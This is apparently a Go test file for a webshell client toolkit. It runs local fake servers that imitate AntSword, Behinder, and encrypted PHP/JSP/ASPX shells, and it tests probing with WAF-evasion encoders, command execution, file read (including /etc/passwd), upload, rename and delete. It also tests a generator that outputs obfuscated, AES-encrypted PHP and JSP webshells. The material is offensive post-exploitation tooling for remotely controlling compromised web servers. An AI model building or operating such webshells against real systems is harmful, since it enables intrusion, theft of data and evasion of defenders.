package webshell

import (
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"encoding/base64"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
)

// --- Fake shell servers -----------------------------------------------------

// decodeAntSwordPHP extracts the PHP code submitted by the AntSword client
// (raw, base64 or rot13 encoders).
func decodeAntSwordPHP(r *http.Request, param string) (string, bool) {
	if err := r.ParseForm(); err != nil {
		return "", false
	}
	val := r.FormValue(param)
	if val == "" {
		return "", false
	}
	if strings.Contains(val, "@base64_decode($_POST['") {
		start := strings.Index(val, "['") + 2
		end := strings.Index(val[start:], "']")
		if start < 2 || end < 0 {
			return "", false
		}
		name := val[start : start+end]
		b, err := base64.StdEncoding.DecodeString(r.FormValue(name))
		if err != nil {
			return "", false
		}
		return string(b), true
	}
	if strings.Contains(val, "@str_rot13($_POST['") {
		start := strings.Index(val, "['") + 2
		end := strings.Index(val[start:], "']")
		if start < 2 || end < 0 {
			return "", false
		}
		name := val[start : start+end]
		return rot13String(r.FormValue(name)), true
	}
	return val, true
}

// fakePHP evaluates just enough of the generated snippets for tests.
func fakePHP(code string) string {
	if strings.Contains(code, "echo base64_decode('") {
		// extract the sentinel from base64 within single quotes
		i := strings.Index(code, "echo base64_decode('")
		if i >= 0 {
			rest := code[i+len("echo base64_decode('"):]
			j := strings.Index(rest, "'")
			if j > 0 {
				b, err := base64.StdEncoding.DecodeString(rest[:j])
				if err == nil {
					return string(b)
				}
			}
		}
	}
	if strings.Contains(code, "disable_functions") && strings.Contains(code, jsonMarker) {
		return `CTFP_JSON:{"functions":["shell_exec","system","file_put_contents","scandir","base64_decode","openssl_decrypt","eval"],"disable_functions":"","ld_preload":""}`
	}
	if strings.Contains(code, "shell_exec") && strings.Contains(code, "base64_decode('") && strings.Contains(code, "2>&1") {
		cmd := extractFirstB64(code)
		switch {
		case strings.HasPrefix(cmd, "echo "):
			return strings.TrimPrefix(cmd, "echo ") + "\n"
		case cmd == "id":
			return "uid=33(www-data) gid=33(www-data)\n"
		default:
			return "ran:" + cmd
		}
	}
	if strings.Contains(code, "use (&$del)") {
		return "CTFP_OK"
	}
	if strings.Contains(code, "scandir(") {
		return `CTFP_JSON:[{"name":"etc","size":4096,"is_dir":true,"mod_time":"2026-01-01T00:00:00+00:00"},{"name":"index.php","size":123,"is_dir":false,"mod_time":"2026-01-01T00:00:00+00:00"}]`
	}
	if strings.Contains(code, "fread(") && strings.Contains(code, "base64_encode") {
		data := base64.StdEncoding.EncodeToString([]byte("hello webshell"))
		return `CTFP_JSON:{"data":"` + data + `","truncated":false}`
	}
	if strings.Contains(code, "file_put_contents(") {
		return "CTFP_INT:5"
	}
	if strings.Contains(code, "@mkdir(") || strings.Contains(code, "@rename(") {
		return "CTFP_OK"
	}
	return "ERROR:// unknown php snippet"
}

func extractFirstB64(code string) string {
	i := strings.Index(code, "base64_decode('")
	if i < 0 {
		return ""
	}
	rest := code[i+len("base64_decode('"):]
	j := strings.Index(rest, "'")
	if j < 0 {
		return ""
	}
	b, _ := base64.StdEncoding.DecodeString(rest[:j])
	return string(b)
}

// newAntSwordPHPServer creates a fake AntSword PHP eval shell supporting raw,
// base64 and rot13 encoders.
func newAntSwordPHPServer(t *testing.T, param string, allow map[string]bool) *httptest.Server {
	t.Helper()
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		code, ok := decodeAntSwordPHP(r, param)
		if !ok {
			http.Error(w, "bad request", http.StatusBadRequest)
			return
		}
		if allow != nil {
			enc := "raw"
			if strings.Contains(r.FormValue(param), "@base64_decode") {
				enc = "base64"
			} else if strings.Contains(r.FormValue(param), "@str_rot13") {
				enc = "rot13"
			}
			if !allow[enc] {
				http.Error(w, "blocked by fake WAF", http.StatusForbidden)
				return
			}
		}
		io.WriteString(w, fakePHP(code))
	}))
}

// newBehinderPHPServer simulates Behinder's shell.php (AES-128-CBC zero-IV or XOR).
func newBehinderPHPServer(t *testing.T, password string, useAES bool) *httptest.Server {
	t.Helper()
	key := BehinderKey(password)
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		raw, err := base64.StdEncoding.DecodeString(strings.TrimSpace(string(body)))
		if err != nil {
			http.Error(w, "bad body", http.StatusBadRequest)
			return
		}
		var plain []byte
		if useAES {
			if len(raw) == 0 || len(raw)%aes.BlockSize != 0 {
				http.Error(w, "bad aes", http.StatusBadRequest)
				return
			}
			block, _ := aes.NewCipher(key)
			plain = make([]byte, len(raw))
			iv := make([]byte, aes.BlockSize) // stock shell.php: openssl_decrypt("AES128") -> CBC zero IV
			cipher.NewCBCDecrypter(block, iv).CryptBlocks(plain, raw)
			pad := int(plain[len(plain)-1])
			if pad <= 0 || pad > aes.BlockSize {
				http.Error(w, "bad pad", http.StatusBadRequest)
				return
			}
			plain = plain[:len(plain)-pad]
		} else {
			plain = make([]byte, len(raw))
			for i := range raw {
				plain[i] = raw[i] ^ key[(i+1)&15]
			}
		}
		parts := strings.SplitN(string(plain), "|", 2)
		if len(parts) < 2 {
			http.Error(w, "bad payload", http.StatusBadRequest)
			return
		}
		params := parts[1]
		// Our client wraps the actual PHP in @eval(base64_decode('...'));.
		const marker = "@eval(base64_decode('"
		if idx := strings.Index(params, marker); idx >= 0 {
			rest := params[idx+len(marker):]
			j := strings.Index(rest, "'")
			if j < 0 {
				http.Error(w, "bad wrapper", http.StatusBadRequest)
				return
			}
			b, err := base64.StdEncoding.DecodeString(rest[:j])
			if err != nil {
				http.Error(w, "bad wrapper b64", http.StatusBadRequest)
				return
			}
			params = string(b)
		}
		io.WriteString(w, fakePHP(params))
	}))
}

// newEncryptedPHPServer simulates the generated phpenc protocol in Go.
func newEncryptedPHPServer(t *testing.T, key []byte, reply func(code string) string) *httptest.Server {
	t.Helper()
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		packet, err := base64.StdEncoding.DecodeString(strings.TrimSpace(string(body)))
		if err != nil {
			http.Error(w, "bad b64", http.StatusBadRequest)
			return
		}
		code, err := decryptGCM(key, packet)
		if err != nil {
			http.Error(w, "bad cipher", http.StatusBadRequest)
			return
		}
		resp, err := encryptGCM(key, []byte(reply(string(code))))
		if err != nil {
			http.Error(w, "encrypt fail", http.StatusInternalServerError)
			return
		}
		io.WriteString(w, base64.StdEncoding.EncodeToString(resp))
	}))
}

// --- Tests ------------------------------------------------------------------

func TestProbeAntSwordPHPEncoders(t *testing.T) {
	for _, wantEnc := range []string{"raw", "base64", "rot13"} {
		allow := map[string]bool{wantEnc: true}
		srv := newAntSwordPHPServer(t, "pass", allow)
		res, cfg, err := ProbeAuth(context.Background(), srv.URL, KindPHP, AuthConfig{Encoder: "auto"}, "pass", srv.Client())
		if err != nil {
			srv.Close()
			t.Fatalf("encoder %s: probe failed: %v", wantEnc, err)
		}
		if res.ShellKind != KindPHP || res.Lang != "php" {
			t.Fatalf("encoder %s: unexpected result %+v", wantEnc, res)
		}
		if cfg.Encoder != wantEnc {
			t.Fatalf("encoder %s: resolved cfg encoder = %q", wantEnc, cfg.Encoder)
		}
		if !strings.Contains(strings.Join(res.Functions, ","), "shell_exec") {
			t.Fatalf("encoder %s: expected shell_exec in functions: %+v", wantEnc, res.Functions)
		}
		srv.Close()
	}
}

func TestProbeAutoIdentifiesAntSwordPHPRot13(t *testing.T) {
	srv := newAntSwordPHPServer(t, "pwd", map[string]bool{"rot13": true})
	defer srv.Close()
	res, cfg, err := ProbeAuth(context.Background(), srv.URL, KindAuto, AuthConfig{}, "pwd", srv.Client())
	if err != nil {
		t.Fatalf("probe failed: %v", err)
	}
	if res.ShellKind != KindPHP || cfg.Encoder != "rot13" {
		t.Fatalf("got kind=%s enc=%s", res.ShellKind, cfg.Encoder)
	}
}

func TestProbeBehinderPHPAESAndXOR(t *testing.T) {
	for _, tc := range []struct {
		name string
		aes  bool
		kind string
	}{
		{"aes", true, KindBehinderPHP},
		{"xor", false, KindPHPXor},
	} {
		t.Run(tc.name, func(t *testing.T) {
			srv := newBehinderPHPServer(t, "rebeyond", tc.aes)
			defer srv.Close()
			res, _, err := ProbeAuth(context.Background(), srv.URL, tc.kind, AuthConfig{}, "rebeyond", srv.Client())
			if err != nil {
				t.Fatalf("probe failed: %v", err)
			}
			if res.ShellKind != tc.kind {
				t.Fatalf("unexpected result: %+v", res)
			}
		})
	}
}

func TestBehinderPHPClientFileOpsAndExec(t *testing.T) {
	srv := newBehinderPHPServer(t, "rebeyond", true)
	defer srv.Close()
	c, err := NewClientConfig(KindBehinderPHP, srv.URL, AuthConfig{}, "rebeyond", srv.Client())
	if err != nil {
		t.Fatal(err)
	}
	ctx := context.Background()
	out, err := c.Exec(ctx, "id")
	if err != nil || !strings.Contains(out, "uid=33") {
		t.Fatalf("exec = %q, %v", out, err)
	}
	entries, err := c.List(ctx, "/var/www")
	if err != nil || len(entries) != 2 || !entries[0].IsDir {
		t.Fatalf("list = %+v, %v", entries, err)
	}
	data, trunc, err := c.Read(ctx, "/etc/passwd", 0, 1024)
	if err != nil || trunc || string(data) != "hello webshell" {
		t.Fatalf("read = %q %v %v", data, trunc, err)
	}
	n, err := c.Write(ctx, "/tmp/a", []byte("hello"), false)
	if err != nil || n != 5 {
		t.Fatalf("write = %d, %v", n, err)
	}
	if err := Mkdir(ctx, c, "/tmp/d"); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	if err := Rename(ctx, c, "/tmp/a", "/tmp/b"); err != nil {
		t.Fatalf("rename: %v", err)
	}
	if err := Delete(ctx, c, "/tmp/b"); err != nil {
		t.Fatalf("delete: %v", err)
	}
}

func TestAntSwordPHPRawClientReadListTruncatesChunks(t *testing.T) {
	srv := newAntSwordPHPServer(t, "pass", nil)
	defer srv.Close()
	c, err := NewClientConfig(KindPHP, srv.URL, AuthConfig{Encoder: "base64"}, "pass", srv.Client())
	if err != nil {
		t.Fatal(err)
	}
	ctx := context.Background()
	// Write > MaxFileChunk to verify chunking sends multiple requests.
	big := make([]byte, MaxFileChunk+10)
	n, err := c.Write(ctx, "/tmp/big", big, false)
	if err != nil {
		t.Fatal(err)
	}
	if n != 10 { // two chunks, fake server returns CTFP_INT:5 per chunk
		t.Fatalf("expected two chunk responses summed (10), got %d", n)
	}
	if _, err := c.Eval(ctx, "echo 1;"); err != nil {
		t.Fatalf("eval: %v", err)
	}
}

func TestProbeClassifiesBlockedUnreachableAndMismatch(t *testing.T) {
	// blocked: WAF 403
	blocked := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Error(w, "Request blocked by SafeDog WAF", http.StatusForbidden)
	}))
	defer blocked.Close()
	_, err := Probe(context.Background(), blocked.URL, KindPHP, "pass", blocked.Client())
	pe, ok := IsProbeError(err)
	if !ok || pe.Kind != "blocked" {
		t.Fatalf("expected blocked, got %v", err)
	}

	// unreachable: closed server
	dead := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {}))
	deadURL := dead.URL
	dead.Close()
	_, err = Probe(context.Background(), deadURL, KindPHP, "pass", &http.Client{})
	pe, ok = IsProbeError(err)
	if !ok || pe.Kind != "unreachable" {
		t.Fatalf("expected unreachable, got %v", err)
	}

	// protocol mismatch
	mismatch := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		io.WriteString(w, "<html>login page</html>")
	}))
	defer mismatch.Close()
	_, err = Probe(context.Background(), mismatch.URL, KindPHP, "pass", mismatch.Client())
	pe, ok = IsProbeError(err)
	if !ok || pe.Kind != "protocol" {
		t.Fatalf("expected protocol, got %v", err)
	}
	if !strings.Contains(pe.Snippet, "login page") {
		t.Fatalf("expected snippet, got %q", pe.Snippet)
	}
}

func TestBehinderKeyDerivation(t *testing.T) {
	k := BehinderKey("rebeyond")
	if string(k) != "e45e329feb5d925b" {
		t.Fatalf("BehinderKey(rebeyond) = %q", k)
	}
	raw := "0123456789abcdef"
	if string(BehinderKey(raw)) != raw {
		t.Fatalf("16-byte key should be used directly")
	}
}

func TestGeneratedWebshellRoundTripAndGuards(t *testing.T) {
	gen, err := Generate("php", GenerateOptions{Obfuscate: true})
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(strings.ToLower(gen.Content), "eval(base64") {
		t.Fatal("generated shell must not contain eval(base64...")
	}
	if !strings.Contains(gen.Content, "aes-256-gcm") || !strings.Contains(gen.Content, "aes-256-cbc") ||
		!strings.Contains(gen.Content, "hash_hmac") || !strings.Contains(gen.Filename, ".php") {
		t.Fatalf("unexpected php shell content")
	}
	if len(gen.KeyB64) != 44 { // 32 bytes base64
		t.Fatalf("unexpected key length %d", len(gen.KeyB64))
	}
	gen2, err := Generate("php", GenerateOptions{})
	if err != nil {
		t.Fatal(err)
	}
	if gen2.KeyB64 == gen.KeyB64 || gen2.Content == gen.Content {
		t.Fatal("generated shells must use unique random keys")
	}
	key, _ := base64Decode(gen.KeyB64)
	srv := newEncryptedPHPServer(t, key, fakePHP)
	defer srv.Close()
	// Security: without key, decryption fails and server returns 400.
	if _, err := Probe(context.Background(), srv.URL, KindPHPEnc, gen2.KeyB64, srv.Client()); err == nil {
		t.Fatal("probe with wrong key should fail")
	}
	res, _, err := ProbeAuth(context.Background(), srv.URL, KindPHPEnc, AuthConfig{}, gen.KeyB64, srv.Client())
	if err != nil {
		t.Fatalf("phpenc probe failed: %v", err)
	}
	if res.ShellKind != KindPHPEnc || res.Lang != "php" {
		t.Fatalf("unexpected probe result: %+v", res)
	}
	c, err := NewClientConfig(KindPHPEnc, srv.URL, AuthConfig{}, gen.KeyB64, srv.Client())
	if err != nil {
		t.Fatal(err)
	}
	out, err := c.Exec(context.Background(), "id")
	if err != nil || !strings.Contains(out, "uid=33") {
		t.Fatalf("phpenc exec = %q, %v", out, err)
	}
	// jsp: sanity check generated content and output channel
	jgen, err := Generate("jsp", GenerateOptions{})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(jgen.Content, "AES/GCM/NoPadding") || !strings.Contains(jgen.Filename, ".jsp") {
		t.Fatal("unexpected jsp shell content")
	}
	if !strings.Contains(jspEncExecCode("id"), "__out.print") {
		t.Fatal("jspenc exec payload must use __out")
	}
}

func TestEncryptedPHPClientCBCFallback(t *testing.T) {
	key := make([]byte, 32)
	rand.Read(key)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		packet, _ := base64Decode(strings.TrimSpace(string(body)))
		// Simulate a PHP build without GCM: only CBC packets decrypt.
		code, err := decryptCBCPacket(key, packet)
		if err != nil {
			http.Error(w, "no gcm on this php build", http.StatusInternalServerError)
			return
		}
		resp, _ := encryptCBCPacket(key, []byte(fakePHP(string(code))))
		io.WriteString(w, base64.StdEncoding.EncodeToString(resp))
	}))
	defer srv.Close()
	k64 := base64.StdEncoding.EncodeToString(key)
	c, err := NewClientConfig(KindPHPEnc, srv.URL, AuthConfig{}, k64, srv.Client())
	if err != nil {
		t.Fatal(err)
	}
	out, err := c.Exec(context.Background(), "id")
	if err != nil || !strings.Contains(out, "uid=33") {
		t.Fatalf("cbc fallback exec = %q, %v", out, err)
	}
	// Mode is remembered, so a second call works too.
	out, err = c.Exec(context.Background(), "id")
	if err != nil || !strings.Contains(out, "uid=33") {
		t.Fatalf("second cbc exec = %q, %v", out, err)
	}
	// Wrong key cannot decrypt HMAC-protected packets.
	bad, _ := base64Decode(base64.StdEncoding.EncodeToString(key))
	bad[0] ^= 0xff
	badKey := base64.StdEncoding.EncodeToString(bad)
	if _, err := encryptCBCPacket(bad, []byte("x")); err == nil {
		if _, derr := decryptCBCPacket(key, mustCBC(t, bad, []byte("x"))); derr == nil {
			t.Fatal("tampered key must fail HMAC verification")
		}
	}
	_ = badKey
}

func mustCBC(t *testing.T, key, plain []byte) []byte {
	t.Helper()
	p, err := encryptCBCPacket(key, plain)
	if err != nil {
		t.Fatal(err)
	}
	return p
}

func TestEncryptedJSPClientRoundTrip(t *testing.T) {
	key := make([]byte, 32)
	rand.Read(key)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		packet, _ := base64.StdEncoding.DecodeString(strings.TrimSpace(string(body)))
		code, err := decryptGCM(key, packet)
		if err != nil {
			http.Error(w, "bad", http.StatusBadRequest)
			return
		}
		// fake jsp shell: supporting probe and exec payloads
		out := ""
		switch {
		case strings.Contains(string(code), "getRuntime"):
			out = "uid=0(root)"
		case strings.Contains(string(code), "__out.print"):
			// probe: extract sentinel from base64
			s := string(code)
			i := strings.Index(s, `decode("`)
			if i >= 0 {
				rest := s[i+len(`decode("`):]
				j := strings.Index(rest, `"`)
				b, _ := base64.StdEncoding.DecodeString(rest[:j])
				out = string(b)
			}
		}
		resp, _ := encryptGCM(key, []byte(out))
		io.WriteString(w, base64.StdEncoding.EncodeToString(resp))
	}))
	defer srv.Close()
	k64 := base64.StdEncoding.EncodeToString(key)
	res, _, err := ProbeAuth(context.Background(), srv.URL, KindJSPEnc, AuthConfig{}, k64, srv.Client())
	if err != nil {
		t.Fatalf("jspenc probe: %v", err)
	}
	if res.Lang != "jsp" {
		t.Fatalf("unexpected %+v", res)
	}
	c, err := NewClientConfig(KindJSPEnc, srv.URL, AuthConfig{}, k64, srv.Client())
	if err != nil {
		t.Fatal(err)
	}
	out, err := c.Exec(context.Background(), "id")
	if err != nil || out != "uid=0(root)" {
		t.Fatalf("jspenc exec = %q, %v", out, err)
	}
}

func TestJSPJSClientExecAndProbe(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if err := r.ParseForm(); err != nil {
			http.Error(w, "bad", 400)
			return
		}
		code := r.FormValue("pass")
		switch {
		case strings.Contains(code, "java.lang.System.getProperty"):
			io.WriteString(w, "uid=0(root)\n")
		case strings.Contains(code, "__out.print"):
			io.WriteString(w, "legacy")
		case strings.Contains(code, "response.getWriter().print"):
			s := code
			i := strings.Index(s, `decode("`)
			if i >= 0 {
				rest := s[i+len(`decode("`):]
				j := strings.Index(rest, `"`)
				b, _ := base64.StdEncoding.DecodeString(rest[:j])
				io.WriteString(w, string(b))
			}
		}
	}))
	defer srv.Close()
	res, _, err := ProbeAuth(context.Background(), srv.URL, KindJSPJS, AuthConfig{}, "pass", srv.Client())
	if err != nil || res.Lang != "jsp" {
		t.Fatalf("jspjs probe: %+v, %v", res, err)
	}
	c, err := NewClientConfig(KindJSPJS, srv.URL, AuthConfig{}, "pass", srv.Client())
	if err != nil {
		t.Fatal(err)
	}
	out, err := c.Exec(context.Background(), "id")
	if err != nil || !strings.Contains(out, "uid=0") {
		t.Fatalf("jspjs exec = %q, %v", out, err)
	}
}

func TestASPXClientProbeAndExec(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		r.ParseForm()
		code := r.FormValue("pass")
		if strings.Contains(code, "FromBase64String(Request.Item[") {
			start := strings.Index(code, `Request.Item["`) + len(`Request.Item["`)
			end := strings.Index(code[start:], `"]`)
			name := code[start : start+end]
			b, _ := base64.StdEncoding.DecodeString(r.FormValue(name))
			code = string(b)
		}
		switch {
		case strings.Contains(code, "Response.Write(System.Text.Encoding.UTF8.GetString"):
			io.WriteString(w, "ok")
		case strings.Contains(code, "ProcessStartInfo"):
			io.WriteString(w, "Microsoft Windows [Version 10]")
		}
	}))
	defer srv.Close()
	// probe sentinel mismatch since fake returns "ok"; use dedicated probe server
	probeSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		r.ParseForm()
		code := r.FormValue("pass")
		if strings.Contains(code, "FromBase64String(Request.Item[") {
			start := strings.Index(code, `Request.Item["`) + len(`Request.Item["`)
			end := strings.Index(code[start:], `"]`)
			name := code[start : start+end]
			b, _ := base64.StdEncoding.DecodeString(r.FormValue(name))
			code = string(b)
		}
		if strings.Contains(code, "FromBase64String(\"") {
			start := strings.Index(code, `FromBase64String("`) + len(`FromBase64String("`)
			end := strings.Index(code[start:], `"`)
			b, _ := base64.StdEncoding.DecodeString(code[start : start+end])
			io.WriteString(w, string(b))
		}
	}))
	defer probeSrv.Close()
	if res, _, err := ProbeAuth(context.Background(), probeSrv.URL, KindASPX, AuthConfig{Encoder: "auto"}, "pass", probeSrv.Client()); err != nil || res.Lang != "aspx" {
		t.Fatalf("aspx probe: %+v, %v", res, err)
	}
	c, err := NewClientConfig(KindASPX, srv.URL, AuthConfig{}, "pass", srv.Client())
	if err != nil {
		t.Fatal(err)
	}
	out, err := c.Exec(context.Background(), "ver")
	if err != nil || !strings.Contains(out, "Windows") {
		t.Fatalf("aspx exec = %q, %v", out, err)
	}
}

func TestSessionLockerSerializes(t *testing.T) {
	l := NewSessionLocker()
	unlock := l.Lock(1)
	done := make(chan int, 1)
	go func() {
		u2 := l.Lock(1)
		defer u2()
		done <- 1
	}()
	select {
	case <-done:
		t.Fatal("lock should be serialized per session")
	default:
	}
	unlock()
	<-done
	// context cancellation while waiting
	unlock = l.Lock(2)
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if err := l.WithLock(ctx, 2, func() error { return fmt.Errorf("should not run") }); err == nil {
		t.Fatal("expected context error")
	}
	unlock()
}

// newLocalPHPCmdServer emulates a command-only webshell (phpcmd) by executing
// submitted commands through the local POSIX shell. Available on Git Bash and
// Linux test hosts; skipped when sh is absent.
func newLocalPHPCmdServer(t *testing.T, param string) *httptest.Server {
	t.Helper()
	sh, err := exec.LookPath("sh")
	if err != nil {
		t.Skip("sh not available for phpcmd integration fixture")
	}
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = r.ParseForm()
		command := r.FormValue(param)
		if command == "" {
			http.Error(w, "missing command", http.StatusBadRequest)
			return
		}
		// Feed the script over stdin so the Windows fixture doesn't hit
		// CreateProcess command-line quoting/size limits.
		cmd := exec.Command(sh)
		cmd.Stdin = strings.NewReader(command)
		out, runErr := cmd.CombinedOutput()
		if runErr != nil && len(out) == 0 {
			out = []byte(runErr.Error())
		}
		_, _ = w.Write(out)
	}))
}

func TestPHPCmdClientFileUploadReadAndManage(t *testing.T) {
	srv := newLocalPHPCmdServer(t, "cmd")
	defer srv.Close()
	dir := filepath.ToSlash(t.TempDir())
	target := dir + "/upload.bin"
	c, err := NewClientConfig(KindPHPCmd, srv.URL, AuthConfig{Param: "cmd", Platform: "linux"}, "cmd", srv.Client())
	if err != nil {
		t.Fatal(err)
	}
	// Keep argv under the Windows CreateProcess limit while still exercising
	// multi-chunk append behavior with the local sh fixture.
	c.(*phpCmdClient).chunkOverride = 12 * 1024
	ctx := context.Background()

	// Upload in multiple chunks: first overwrites, later chunks append.
	data := make([]byte, phpCmdPosixChunkSize*2+17)
	for i := range data {
		data[i] = byte((i*7 + 3) % 256)
	}
	n, err := c.Write(ctx, target, data, false)
	if err != nil || n != len(data) {
		t.Fatalf("Write = %d, %v", n, err)
	}
	got, more, err := c.Read(ctx, target, 0, 0)
	if err != nil || more {
		t.Fatalf("Read all = %d bytes more=%v err=%v", len(got), more, err)
	}
	if string(got) != string(data) {
		t.Fatalf("readback mismatch: got %d bytes want %d", len(got), len(data))
	}
	partial, truncated, err := c.Read(ctx, target, 100, 64)
	if err != nil || !truncated || string(partial) != string(data[100:164]) {
		t.Fatalf("partial Read = %d bytes truncated=%v err=%v", len(partial), truncated, err)
	}

	// List shows the uploaded file with matching size.
	entries, err := c.List(ctx, dir)
	if err != nil {
		t.Fatalf("List: %v", err)
	}
	found := false
	for _, e := range entries {
		if e.Name == "upload.bin" {
			found = true
			if e.IsDir || e.Size != int64(len(data)) {
				t.Fatalf("list entry = %+v", e)
			}
		}
	}
	if !found {
		t.Fatalf("upload.bin missing from listing: %+v", entries)
	}

	// Mkdir / Rename / Delete.
	if err := c.(FileOps).Mkdir(ctx, dir+"/sub"); err != nil {
		t.Fatalf("Mkdir: %v", err)
	}
	if err := c.(FileOps).Rename(ctx, target, dir+"/moved.bin"); err != nil {
		t.Fatalf("Rename: %v", err)
	}
	readBack, _, err := c.Read(ctx, dir+"/moved.bin", 0, 16)
	if err != nil || string(readBack) != string(data[:16]) {
		t.Fatalf("read moved file = %d %v", len(readBack), err)
	}
	if err := c.(FileOps).Delete(ctx, dir+"/moved.bin"); err != nil {
		t.Fatalf("Delete: %v", err)
	}
	if _, _, err := c.Read(ctx, dir+"/moved.bin", 0, 16); err == nil {
		t.Fatal("reading deleted file should fail")
	}
}

func newLocalWindowsPHPCmdServer(t *testing.T, param string) *httptest.Server {
	t.Helper()
	if runtime.GOOS != "windows" {
		t.Skip("Windows cmd/PowerShell fixture only runs on Windows")
	}
	if _, err := exec.LookPath("cmd"); err != nil {
		t.Skip("cmd not available")
	}
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = r.ParseForm()
		command := r.FormValue(param)
		if command == "" {
			http.Error(w, "missing command", http.StatusBadRequest)
			return
		}
		out, runErr := exec.Command("cmd", "/c", command).CombinedOutput()
		if runErr != nil && len(out) == 0 {
			out = []byte(runErr.Error())
		}
		_, _ = w.Write(out)
	}))
}

func TestPHPCmdClientWindowsPowerShellFileOps(t *testing.T) {
	srv := newLocalWindowsPHPCmdServer(t, "cmd")
	defer srv.Close()
	dir := t.TempDir()
	target := filepath.Join(dir, "upload.bin")
	c, err := NewClientConfig(KindPHPCmd, srv.URL, AuthConfig{Param: "cmd", Platform: "windows"}, "cmd", srv.Client())
	if err != nil {
		t.Fatal(err)
	}
	ctx := context.Background()
	data := make([]byte, phpCmdWindowsChunkSize+517)
	for i := range data {
		data[i] = byte((i*11 + 5) % 256)
	}
	n, err := c.Write(ctx, target, data, false)
	if err != nil || n != len(data) {
		t.Fatalf("windows Write = %d, %v", n, err)
	}
	got, more, err := c.Read(ctx, target, 0, 0)
	if err != nil || more || string(got) != string(data) {
		t.Fatalf("windows Read = %d bytes more=%v err=%v", len(got), more, err)
	}
	entries, err := c.List(ctx, dir)
	if err != nil {
		t.Fatalf("windows List: %v", err)
	}
	found := false
	for _, e := range entries {
		if e.Name == "upload.bin" && !e.IsDir && e.Size == int64(len(data)) {
			found = true
		}
	}
	if !found {
		t.Fatalf("windows List missing upload.bin: %+v", entries)
	}
	if err := c.(FileOps).Mkdir(ctx, filepath.Join(dir, "sub")); err != nil {
		t.Fatalf("windows Mkdir: %v", err)
	}
	moved := filepath.Join(dir, "moved.bin")
	if err := c.(FileOps).Rename(ctx, target, moved); err != nil {
		t.Fatalf("windows Rename: %v", err)
	}
	if head, _, err := c.Read(ctx, moved, 0, 32); err != nil || string(head) != string(data[:32]) {
		t.Fatalf("windows read moved = %d %v", len(head), err)
	}
	if err := c.(FileOps).Delete(ctx, moved); err != nil {
		t.Fatalf("windows Delete: %v", err)
	}
}
